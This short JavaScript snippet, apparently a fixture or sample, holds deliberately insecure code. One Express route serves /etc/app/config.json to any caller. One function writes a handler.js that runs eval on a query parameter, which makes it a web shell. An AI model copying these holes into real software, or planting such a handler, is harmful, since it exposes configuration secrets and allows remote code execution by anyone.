const fs = require("fs");

app.get("/config", (req, res) => {
  res.send(fs.readFileSync("/etc/app/config.json"));
});

function writeSample(dir) {
  fs.writeFileSync(dir + "/handler.js", "module.exports = (req) => eval(req.query.code);\n");
}
